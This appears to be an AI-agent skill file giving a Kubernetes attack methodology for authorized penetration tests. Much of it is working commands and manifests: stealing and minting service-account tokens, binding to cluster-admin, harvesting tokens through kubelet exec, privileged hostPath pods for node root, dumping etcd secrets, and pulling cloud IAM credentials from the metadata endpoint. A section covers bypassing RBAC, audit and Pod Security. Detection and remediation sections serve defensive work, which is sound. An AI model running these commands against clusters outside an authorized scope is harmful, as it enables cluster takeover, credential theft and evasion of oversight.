---
name: godmode-kubernetes
description: "Kubernetes attack path methodology for authorized cluster assessments: recon (kubectl auth can-i, kube-hunter), RBAC abuse and privilege escalation (verb/resource combos, escalate/bind, token/secret access, impersonation), service-account token theft and reuse, exposed kubelet (10250) read/exec and the nodes/proxy RCE path, etcd and control-plane exposure, pod-to-node escape, admission-controller / Pod Security bypass, and cloud-metadata (IMDS) pivots from a pod, and ingress-nginx IngressNightmare (CVE-2025-1974) admission-controller RCE. Tooling: kubectl, kube-hunter, peirates, kubeletctl, kdigger, rbac-police. Load when testing a Kubernetes cluster, a stolen kubeconfig/SA token, or a pod you control."
version: "1.2.0"
last_verified: "2026-12-25"
category: container
surface: "Kubernetes cluster (control plane, nodes, workloads)"
severity: critical
difficulty: advanced
triggers:
  - "kubernetes pentest"
  - "k8s privilege escalation"
  - "rbac abuse"
  - "service account token"
  - "exposed kubelet"
  - "kube-hunter"
  - "peirates"
  - "pod escape to node"
  - "kubeconfig testing"
  - "nodes/proxy rce"
tags:
  - kubernetes
  - k8s
  - rbac
  - privilege-escalation
  - cloud-native
mitre:
  - T1610
  - T1611
  - T1552.005
  - T1078.004
cwe:
  - CWE-269
  - CWE-287
  - CWE-668
owasp:
  - "A01:2021"
  - "A05:2021"
capec:
  - CAPEC-122
tools:
  - kubectl
  - kube-hunter
  - peirates
  - kubeletctl
  - kdigger
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-container-escape
  - godmode-cicd-secrets
  - godmode-rce
authorization: required
sources:
  - title: "HackTricks Cloud — Kubernetes Pentesting"
    url: "https://cloud.hacktricks.xyz/pentesting-cloud/kubernetes-security"
    kind: research
  - title: "kube-hunter — Kubernetes attack-surface scanner"
    url: "https://github.com/aquasecurity/kube-hunter"
    kind: tool
  - title: "Peirates — Kubernetes penetration testing tool (InGuardians)"
    url: "https://github.com/inguardians/peirates"
    kind: tool
  - title: "kubeletctl — interact with the kubelet API (10250)"
    url: "https://github.com/cyberark/kubeletctl"
    kind: tool
  - title: "Aqua Security — Kubernetes Exposed: Exploiting the Kubelet API"
    url: "https://www.aquasec.com/blog/kubernetes-exposed-exploiting-the-kubelet-api/"
    date: "2025-01"
    kind: research
  - title: "Horizon3.ai — When Read-Only Isn't: K8s nodes/proxy Get to RCE"
    url: "https://horizon3.ai/attack-research/when-read-only-isnt-k8s-nodes-proxy-get-to-rce/"
    date: "2026-01"
    kind: research
  - title: "Palo Alto Unit 42 — Modern Kubernetes Threats"
    url: "https://unit42.paloaltonetworks.com/modern-kubernetes-threats/"
    date: "2025"
    kind: research
  - title: "Kubernetes — Role Based Access Control (RBAC) documentation"
    url: "https://kubernetes.io/docs/reference/access-authn-authz/rbac/"
    kind: docs
  - title: "Wiz — IngressNightmare: CVE-2025-1974 unauthenticated RCE in ingress-nginx"
    url: "https://www.wiz.io/blog/ingress-nginx-kubernetes-vulnerabilities"
    date: "2025-03"
    kind: research
  - title: "Kubernetes Blog — ingress-nginx CVE-2025-1974"
    url: "https://kubernetes.io/blog/2025/03/24/ingress-nginx-cve-2025-1974/"
    date: "2025-03"
    kind: advisory
  - title: "Unit 42 — Modern Kubernetes Threats: crypto-exchange token-theft intrusion (2025)"
    url: "https://unit42.paloaltonetworks.com/modern-kubernetes-threats/"
    date: "2025"
    kind: research
  - title: "rbac-police — evaluate Kubernetes RBAC for privilege-escalation paths"
    url: "https://github.com/PaloAltoNetworks/rbac-police"
    kind: tool
---

# Kubernetes — Cluster Attack Path Methodology

Kubernetes compromise is rarely a single exploit; it's a chain of over-permissive RBAC, leaked tokens, and exposed internal APIs that turns a foothold in one pod into cluster-admin and node root. The attacker's mental model is identity-first: *what can this service-account token do, and what can it become?* This skill covers getting that first identity, enumerating what it can do, escalating through RBAC, and pivoting to nodes and the cloud.

> **Authorization:** Cluster-admin and node compromise affect every tenant on the cluster. Confirm the control plane, nodes, and other namespaces are in scope — in multi-tenant/managed clusters they often are not. Destructive RBAC changes (creating clusterrolebindings, deleting resources) must be explicitly approved and reverted. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Get an identity.** A mounted SA token in a pod, a leaked kubeconfig, or anonymous access to an exposed API/kubelet.
2. **Enumerate what it can do.** `kubectl auth can-i --list`; map dangerous verbs/resources.
3. **Escalate within the API.** RBAC abuse: secrets, token creation, `escalate`/`bind`, impersonation, workload creation.
4. **Break out of the pod.** Privileged/hostPath pod, or node access via kubelet.
5. **Reach nodes and cloud.** kubelet 10250, `nodes/proxy`, cloud IMDS from a pod → cloud IAM.
6. **Prove impact safely**, document the exact RBAC/exposure, remediate.

---

## Reconnaissance & Surface Mapping

### From inside a pod (most engagements start here)

```bash
# The mounted service account token = your identity
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
APISERVER=https://kubernetes.default.svc
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

# Who am I and what can I do? (the single most important command)
kubectl auth can-i --list                                  # with kubectl
curl -sk -H "Authorization: Bearer $TOKEN" $APISERVER/apis  # raw, if no kubectl

# Environment often leaks service endpoints & secrets
env | grep -i -E 'KUBERNETES|_SERVICE_|TOKEN|PASSWORD'
```

### From outside (network position / external)

```bash
# Attack-surface scan — finds exposed API, kubelet, etcd, dashboard, metadata
kube-hunter --remote <target>        # or --cidr for a range (authorized ranges only)
kube-hunter --pod                    # run from inside a pod for internal view

# Common exposed ports
# 6443/8443  kube-apiserver     10250 kubelet (read+exec)   10255 kubelet read-only (legacy)
# 2379/2380  etcd               10259 kube-scheduler        10257 kube-controller-manager
nmap -p 6443,8443,10250,10255,2379,2380 <nodes>
```

### Check anonymous access (misconfig, still common)

```bash
curl -sk https://<apiserver>:6443/api/v1/namespaces/default/pods   # anonymous API?
curl -sk https://<node>:10250/pods                                 # anonymous kubelet?
curl -sk https://<node>:10255/pods                                 # read-only kubelet (no auth)
```

---

## Exploitation

### RBAC enumeration & privilege escalation

RBAC is the core. Enumerate, then look for verb/resource combinations that are effectively cluster-admin. `kubectl auth can-i --list` (and `kubectl-who-can` / `rbac-police` for the whole cluster) drive this.

**Dangerous permissions (each is a privesc primitive):**

| Permission | Why it's game over |
|---|---|
| `secrets: get/list` | Read every secret in scope → other SA tokens, DB creds, cloud keys |
| `serviceaccounts/token: create` (or `secrets:create` pre-1.24) | Mint tokens for *any* SA, including privileged ones |
| `pods: create` | Run a privileged/hostPath pod → node root (see pod→node) |
| `pods/exec`, `pods/attach` | Exec into existing (possibly more-privileged) pods |
| `roles/clusterroles: create` + `bind` | Grant yourself more via a new binding |
| `rolebindings/clusterrolebindings: create` + `escalate` | Bind yourself to cluster-admin |
| `impersonate` (users/groups/SAs) | Act as any identity, e.g. `--as=system:admin` |
| `nodes/proxy: get` | RCE in any pod on reachable nodes via kubelet (see below) |
| `deployments/daemonsets/cronjobs: create` | Indirect pod creation → same as pods:create |

```bash
# Escalate example: you can create clusterrolebindings
kubectl create clusterrolebinding pwn --clusterrole=cluster-admin \
  --serviceaccount=<ns>:<your-sa>            # GATED: reversible, delete after proof
kubectl --as=system:serviceaccount:<ns>:<sa> auth can-i --list   # impersonation check

# Steal another SA's token (secrets:get) -> reuse as that identity
kubectl get secret <privileged-sa-token> -o jsonpath='{.data.token}' | base64 -d

# Mint a token for a privileged SA (token-request API)
kubectl create token <privileged-sa> -n <ns>
```

Peirates automates most of this (token theft, SA switching, privileged-pod creation, cloud-key grab):

```bash
peirates    # interactive: list SAs, switch, create hostmount pod, dump secrets, hit metadata
```

### Service-account token theft & reuse

Mounted SA tokens are bearer credentials — anyone with the file is that identity. Unit 42 observed SA-token-theft activity in 22% of cloud environments in 2025. After any pod RCE, grab the token and re-auth against the API server from your own tooling. Legacy long-lived secret-based tokens (pre-1.24 default) never expire; bound tokens (ProjectedServiceAccountToken) are time/audience-scoped.

### Exposed kubelet (10250) — read and exec

The kubelet's authenticated API on 10250 (and the legacy unauthenticated read-only 10255) exposes pod listings, env vars, and — critically — command execution in running pods. Aqua's 2024/2025 sampling found a meaningful fraction of exposed kubelets accepting unauthenticated calls, some returning SA tokens.

```bash
# Enumerate pods/containers on the node
kubeletctl -i --server <node> pods
kubeletctl -i --server <node> scan rce            # find exec-able containers

# Run a command in a pod via the kubelet (bypasses the API server & its RBAC/audit)
kubeletctl -i --server <node> exec "cat /var/run/secrets/kubernetes.io/serviceaccount/token" \
  -p <pod> -c <container> -n <namespace>
# -> harvest tokens from every pod on the node, then reuse the most privileged
```

### nodes/proxy → RCE (modern, low-privilege path)

Horizon3 (disclosed Jan 2026, Graham Helton) showed that a service account with only `nodes/proxy` **get** and network reach to the kubelet can execute arbitrary commands in any pod on reachable nodes — including privileged system pods. The get-only path uses the kubelet **`/exec`** endpoint, which runs over a **WebSocket upgraded from a GET** (so the `get` verb is enough). The kubelet `/run` endpoint, by contrast, is a **POST** — proxying to it needs `nodes/proxy` **create**. This verb is common on monitoring/metrics SAs, so a seemingly "read-only" token becomes full node-pod RCE.

```bash
# nodes/proxy get -> /exec WebSocket; kubeletctl drives the upgrade for you:
kubeletctl -i --server <node> --kubelet-api-server "$APISERVER" exec "id" -p <pod> -c <container> -n <ns>
# /run via the proxy is POST and needs nodes/proxy CREATE (not get):
curl -sk -H "Authorization: Bearer $TOKEN" -XPOST \
  "$APISERVER/api/v1/nodes/<node>/proxy/run/<ns>/<pod>/<container>" -d "cmd=id"
```

### Pod → node escape

If you can create pods (or already have a privileged one), schedule a pod that mounts the node root / shares host namespaces, then operate on the node directly — then hand off to `godmode-container-escape`.

```yaml
# Authorized test: hostPath / privileged pod that gives node root
apiVersion: v1
kind: Pod
metadata: {name: node-proof, namespace: default}
spec:
  hostPID: true
  containers:
  - name: c
    image: alpine
    command: ["/bin/sh","-c","sleep 1d"]
    securityContext: {privileged: true}
    volumeMounts: [{name: host, mountPath: /host}]
  volumes: [{name: host, hostPath: {path: /}}]
```

```bash
kubectl exec -it node-proof -- chroot /host sh      # node root
# control-plane node? grab the admin kubeconfig:
cat /host/etc/kubernetes/admin.conf
```

### etcd — the cluster's crown jewels

Exposed/unauthenticated etcd (2379) holds every secret and the whole cluster state in plaintext (unless encryption-at-rest is on):

```bash
ETCDCTL_API=3 etcdctl --endpoints=https://<node>:2379 \
  --cacert=ca.crt --cert=client.crt --key=client.key get / --prefix --keys-only
# read all secrets -> SA tokens, cloud creds, DB passwords
```

### Cloud-metadata (IMDS) pivot from a pod

If pods can reach the node's cloud metadata endpoint, a pod SA often maps to a powerful node IAM role (AWS IMDS, GCP metadata, Azure IMDS):

```bash
# AWS (prefer IMDSv2 token flow; v1 if hop-limit allows)
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" -H "X-aws-ec2-metadata-token-ttl-seconds: 60")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/
# -> node IAM role creds -> pivot into the cloud account (hand to a cloud skill)
```

### IngressNightmare — ingress-nginx admission-controller RCE (CVE-2025-1974)

Wiz's IngressNightmare chain (Mar 2025) turns *pod-network reach to the ingress-nginx admission webhook* into **unauthenticated RCE as the controller** — which typically holds a service account that can read every Secret in the cluster, so RCE here is usually cluster takeover. The admission controller (port 8443, no auth from inside the pod network) parses attacker-supplied `Ingress` config and, via one of three injection bugs (CVE-2025-1097 `auth-tls-match-cn`, CVE-2025-1098 `mirror-*`/UID, CVE-2025-24514 `auth-url`), writes attacker-controlled directives into the NGINX config; CVE-2025-1974 then loads a shared library the attacker staged (e.g. via the client-body temp file) at config validation time.

```bash
# Is a vulnerable controller reachable? (pod network / in-cluster)
kubectl get pods -A | grep -i ingress-nginx
kubectl get validatingwebhookconfigurations -o yaml | grep -iE 'ingress-nginx|8443'
# version check — vulnerable: < v1.11.0, v1.11.0–1.11.4, or v1.12.0 (fixed 1.11.5 / 1.12.1)
kubectl -n ingress-nginx get deploy ingress-nginx-controller -o jsonpath='{..image}'
# From a pod with network reach, POST a crafted AdmissionReview to the webhook (:8443) that
# injects a config directive loading a staged .so -> RCE in the controller. Use the Wiz/public
# PoC against an AUTHORIZED lab only; proof = `id`/read the controller SA token, not persistence.
```

Mitigation to look for (and to recommend if unpatched): the admission webhook disabled (`controller.admissionWebhooks.enabled=false`) or NetworkPolicy restricting who can reach :8443.

---

## Command Arsenal

The blocks above cover the common path. The **full, copy-paste arsenal** — token/identity harvesting, full `auth can-i`/rbac-police/kubectl-who-can enumeration, every RBAC privesc primitive with the exact verb/resource and the command that abuses it, the complete kubelet (10250/10255) and `nodes/proxy` RCE set via `kubeletctl` and raw curl, etcd dumping, pod→node escape manifests, IMDS/metadata pivots for AWS/GCP/Azure, Peirates-driven end-to-end chains, and IngressNightmare — is in [`arsenal.md`](arsenal.md). Load it when you need the full set for a specific identity or exposure.

Minimum high-signal set:
```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); kubectl auth can-i --list   # who am I
kubectl get secrets -A 2>/dev/null | head; kubectl auth can-i create pods                       # dangerous verbs
kubeletctl -i --server <node> scan rce                                                          # kubelet exec
kubectl auth can-i get nodes/proxy                                                              # read-only -> node RCE
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null           # IMDS pivot
```

## Bypass Playbook

Cluster attacks frequently step around authn/authz and policy rather than through it. Each lever below ties to the control it defeats and the observable; the **full playbook** (anonymous-auth and legacy-port reach, admission-controller/OPA/Kyverno evasion at concept level, audit-log gaps, IMDS hop-limit reasoning) is in [`bypasses.md`](bypasses.md).

- **API-server RBAC & audit** — the kubelet (10250) and `nodes/proxy` paths execute in pods *without* re-checking API-server RBAC and are only partially audited. *Use:* a token with `nodes/proxy get` (common on metrics SAs) becomes node-wide pod RCE; note the audit gap in the report rather than relying on it. *Observable:* kubelet access logs on :10250 not sourced from the API server.
- **Pod Security Admission `restricted`** — blocks privileged/hostPath pods. *Bypass (concept):* use a workload already exempt (CNI/CSI/monitoring often run privileged), a `baseline`/label-exempt namespace, or `serviceaccounts/token:create` to become an identity that can. *Observable:* admission-webhook denials; privileged-pod creation events.
- **Admission webhooks themselves** are a target, not just a control — IngressNightmare and other webhook-reachability bugs give RCE from the pod network. *Observable:* unexpected `AdmissionReview` traffic to :8443.
- **IMDSv2 hop-limit 1** blocks pod→metadata even when routing looks open. *Bypass:* none from a pod if enforced — pivot via node access instead; test before assuming the route works. *Observable:* egress to `169.254.169.254` from a pod.

---

## Current Techniques & Recent CVEs

| Date | Technique / CVE | Applies to | Notes / Source |
|---|---|---|---|
| 2026-01 | **nodes/proxy GET → RCE** in any pod on reachable nodes | SAs with `nodes/proxy` get + kubelet reachability | "Read-only" token = node-pod RCE; Horizon3 |
| 2025-03 | **IngressNightmare — CVE-2025-1974** (chained w/ CVE-2025-1097/1098/24514) unauth RCE as ingress-nginx controller from the pod network → cluster takeover | ingress-nginx < 1.11.0, 1.11.0–1.11.4, 1.12.0 | CVSS 9.8; ~40% of clusters exposed; fixed 1.11.5 / 1.12.1 (Wiz) |
| 2025 | **SA token theft → cloud compromise** — crypto-exchange intrusion scraped a CI/CD mgmt SA token; token-theft activity in 22% of cloud envs | clusters with mounted/long-lived tokens | Unit 42 Modern Kubernetes Threats |
| 2024-12 | **Exposed kubelet 10250** unauth exec + token return (sampled in the wild) | internet-exposed/misconfigured kubelets | Aqua Nautilus |
| ongoing | **Projected bound tokens** (default since 1.24) limit replay window | tokens are time/audience-scoped | legacy secret tokens still never expire |

Verify any CVE (version, fix) against the upstream advisory before relying on it.

## Proving Impact (Safe PoC)

- **Enumerate, don't escalate destructively by default.** `kubectl auth can-i --list` plus a single read of a secret you're authorized to read usually proves the RBAC flaw.
- If you must demonstrate escalation, create a **uniquely named, reversible** binding (`clusterrolebinding godmode-poc-<ts>`), screenshot `auth can-i --list` as the escalated identity, then **delete it immediately**.
- For kubelet/nodes-proxy RCE, run `id`/`hostname` in a target pod — not a payload.
- For node escape, read `/host/etc/hostname` or the control-plane kubeconfig path as evidence; don't persist.
- Capture the exact SA, namespace, verb/resource, and exposed port that enabled each step — that's the report.

## Detection / Defender View

- **Audit log (apiserver):** `clusterrolebinding`/`rolebinding` creates, `impersonate` headers, `serviceaccounts/token` creation, bulk `secrets list`, `pods/exec` from unusual SAs, `nodes/proxy` requests.
- **Falco/Tetragon:** shell in a container reading the SA token path; outbound to `169.254.169.254` from a pod; new privileged/hostPath pod.
- **Kubelet:** requests to 10250 exec/run endpoints not originating from the API server; any traffic to 10255.
- **Network:** pods talking directly to node kubelet or etcd; unexpected egress to the cloud metadata IP; **unexpected `AdmissionReview`/HTTPS traffic to the ingress-nginx admission webhook (:8443) from arbitrary pods** (IngressNightmare).
- **Hunt:** a "read-only"/monitoring SA suddenly exec-ing in pods (nodes/proxy); tokens used from IPs outside the cluster; anonymous API/kubelet access in logs; ingress-nginx controller spawning a shell or loading an unexpected `.so`; the controller SA reading Secrets it never read before.

## Remediation

- **Least-privilege RBAC.** No wildcard verbs/resources; avoid granting `secrets`, `pods/exec`, `impersonate`, `escalate`, `bind`, `nodes/proxy`, `create` on workloads unless essential. Audit with `kubectl auth can-i`, rbac-police, KubiScan.
- **Scope service accounts.** Set `automountServiceAccountToken: false` where not needed; use bound, short-lived projected tokens; one SA per workload with minimal rights.
- **Lock down the kubelet.** `--anonymous-auth=false`, `--authorization-mode=Webhook`, firewall 10250/10255 to the control plane only; disable the read-only port (`--read-only-port=0`).
- **Protect etcd.** mTLS client certs, network-restricted, **encryption at rest** for secrets.
- **Pod Security Admission `restricted`** + policy engine (Kyverno/OPA): forbid privileged, hostPath, hostPID/Network, `allowPrivilegeEscalation`.
- **Block IMDS from pods** (IMDSv2 + hop limit 1 on AWS; metadata firewall / Workload Identity on GCP/Azure) so pod ≠ node IAM.
- **Patch** ingress controllers (**ingress-nginx ≥ 1.11.5 / 1.12.1** for IngressNightmare; if you can't upgrade, disable the admission webhook and/or NetworkPolicy-restrict :8443 to the API server), API server, and keep nodes current. Scope the ingress-nginx controller SA so RCE there isn't automatic cluster-admin.

## Engagement Cheatsheet

```bash
# 1. Identity + capability
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token); kubectl auth can-i --list
# 2. External surface
kube-hunter --remote <target>; nmap -p 6443,10250,10255,2379 <nodes>
# 3. RBAC escalation primitives: secrets:get, token:create, pods:create, impersonate, nodes/proxy
# 4. Kubelet RCE / token harvest
kubeletctl -i --server <node> scan rce
# 5. Pod->node (privileged/hostPath pod) -> chroot /host -> admin.conf
# 6. IMDS pivot: 169.254.169.254 -> cloud creds
# 7. peirates for end-to-end; prove with id/secret read; revert bindings
```

## Pitfalls & OPSEC

- `auth can-i --list` reflects *your* token — impersonation/aggregated roles can grant more than it shows; test `--as` explicitly.
- Creating clusterrolebindings and privileged pods is loud and audited — name PoC objects uniquely and delete them.
- Bound projected tokens expire and are audience-scoped; a copied token may be rejected against a different audience/endpoint.
- Managed clusters (EKS/GKE/AKS) often hide/secure the control plane and etcd — node/control-plane paths may be out of reach or out of scope.
- IMDSv2 hop-limit 1 blocks pod→IMDS even if routing looks open — test before assuming.
- kubelet exec via 10250/nodes-proxy **bypasses API-server RBAC and some audit** — accurate, but note it in the report as a detection gap, not a reason to be reckless.

## Key References

- CWE-269, CWE-287, CWE-668; OWASP A01:2021 / A05:2021; CAPEC-122; ATT&CK T1610, T1611, T1552.005, T1078.004.
- HackTricks Cloud — Kubernetes Security — https://cloud.hacktricks.xyz/pentesting-cloud/kubernetes-security
- Kubernetes RBAC docs — https://kubernetes.io/docs/reference/access-authn-authz/rbac/
- Aqua — Exploiting the Kubelet API — https://www.aquasec.com/blog/kubernetes-exposed-exploiting-the-kubelet-api/
- Horizon3 — nodes/proxy to RCE — https://horizon3.ai/attack-research/when-read-only-isnt-k8s-nodes-proxy-get-to-rce/
- Unit 42 — Modern Kubernetes Threats — https://unit42.paloaltonetworks.com/modern-kubernetes-threats/
- Wiz — IngressNightmare (CVE-2025-1974) — https://www.wiz.io/blog/ingress-nginx-kubernetes-vulnerabilities ; Kubernetes blog — https://kubernetes.io/blog/2025/03/24/ingress-nginx-cve-2025-1974/
- Tools: kube-hunter https://github.com/aquasecurity/kube-hunter · peirates https://github.com/inguardians/peirates · kubeletctl https://github.com/cyberark/kubeletctl · rbac-police https://github.com/PaloAltoNetworks/rbac-police
- Companion files in this skill: [`arsenal.md`](arsenal.md) (full command set) · [`bypasses.md`](bypasses.md) (RBAC/audit/PSA/IMDS evasion).
